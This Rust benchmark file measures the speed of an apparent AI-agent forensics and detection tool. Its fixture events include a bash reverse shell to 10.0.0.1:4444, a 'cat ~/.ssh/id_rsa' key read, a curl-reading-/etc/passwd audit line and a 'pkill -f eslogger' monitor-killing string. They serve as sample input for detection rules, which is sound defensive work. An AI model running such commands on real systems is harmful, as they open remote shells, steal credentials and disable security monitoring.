//! Performance benchmarks for the hot paths of the Rust rewrite.
//!
//! Run with:
//!
//! ```sh
//! cargo bench -p agentdfir-cli --bench perf
//! ```
//!
//! Quick smoke test (compiles and runs each bench once, no statistics):
//!
//! ```sh
//! cargo bench -p agentdfir-cli --bench perf -- --test-mode
//! ```
//!
//! ## Go comparison
//!
//! To compare against the Go implementation on the same input, run both
//! binaries on the same transcript and compare wall time with `time`:
//!
//! ```sh
//! time agentdfir-go analyze transcript.jsonl
//! time agentdfir analyze transcript.jsonl
//! ```
//!
//! Use the same transcript file, the same machine, and repeat each run a
//! few times; the criterion numbers above are for the individual library
//! functions, while `time` measures end-to-end CLI startup plus work.

use std::io::Cursor;
use std::path::PathBuf;

use agentdfir_abliteration_detector::parse_jsonl;
use agentdfir_analysis::analyze_full;
use agentdfir_collector::collect_file;
use agentdfir_detect::{builtin_rules, Event};
use criterion::{black_box, criterion_group, criterion_main, Criterion};

/// Deterministic ~1 MiB payload for `collect_file`. Written once in setup
/// and reused for every iteration so the benchmark measures hashing/IO,
/// not file creation.
fn write_bench_file() -> PathBuf {
    let path = std::env::temp_dir().join(format!(
        "agentdfir-bench-{}-collect.bin",
        std::process::id()
    ));
    let mut data = Vec::with_capacity(1 << 20);
    let chunk: &[u8] = b"agentdfir bench payload line\n";
    while data.len() < (1 << 20) {
        data.extend_from_slice(chunk);
    }
    data.truncate(1 << 20);
    std::fs::write(&path, &data).expect("write bench file");
    path
}

/// Synthetic JSONL transcript: 200 turns, each a valid `TranscriptTurn`.
fn synthetic_transcript() -> Vec<u8> {
    let mut out = Vec::new();
    for i in 0..200 {
        let line = format!(
            "{{\"prompt\":\"bench prompt {i} reverse shell payload\",\"response\":\"bench response {i} pkill -f eslogger\"}}\n"
        );
        out.extend_from_slice(line.as_bytes());
    }
    out
}

fn bench_collect_file(c: &mut Criterion) {
    let path = write_bench_file();
    c.bench_function("collect_file", |b| {
        b.iter(|| {
            let result = collect_file(
                black_box(&path),
                black_box(None),
                black_box("2026-01-01T00:00:00Z"),
            );
            black_box(result)
        });
    });
    let _ = std::fs::remove_file(&path);
}

fn bench_parse_jsonl(c: &mut Criterion) {
    let input = synthetic_transcript();
    c.bench_function("parse_jsonl", |b| {
        b.iter(|| {
            let result = parse_jsonl(Cursor::new(black_box(input.clone())));
            black_box(result)
        });
    });
}

fn bench_analyze_full(c: &mut Criterion) {
    let events = vec![
        Event {
            id: "e1".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        },
        Event {
            id: "e2".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "/usr/bin/curl https://example.com".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        },
        Event {
            id: "e3".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "cat ~/.ssh/id_rsa".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        },
    ];
    let rules = builtin_rules();
    let endpoint = r#"type=SYSCALL msg=audit(1.2:3): exe="/usr/bin/curl" name="/etc/passwd""#;
    let mcp = r#"{"mcpServers":{"fs":{"command":"npx","args":["-y","@modelcontextprotocol/server-filesystem"]}}}"#;
    let pkg = r#"{"dependencies":{"left-pad":"^1.0.0"}}"#;

    c.bench_function("analyze_full", |b| {
        b.iter(|| {
            let result = analyze_full(
                black_box(&events),
                black_box(&rules),
                black_box(Some(endpoint)),
                black_box(Some(mcp)),
                black_box(Some(pkg)),
            );
            black_box(result)
        });
    });
}

criterion_group!(
    benches,
    bench_collect_file,
    bench_parse_jsonl,
    bench_analyze_full
);
criterion_main!(benches);
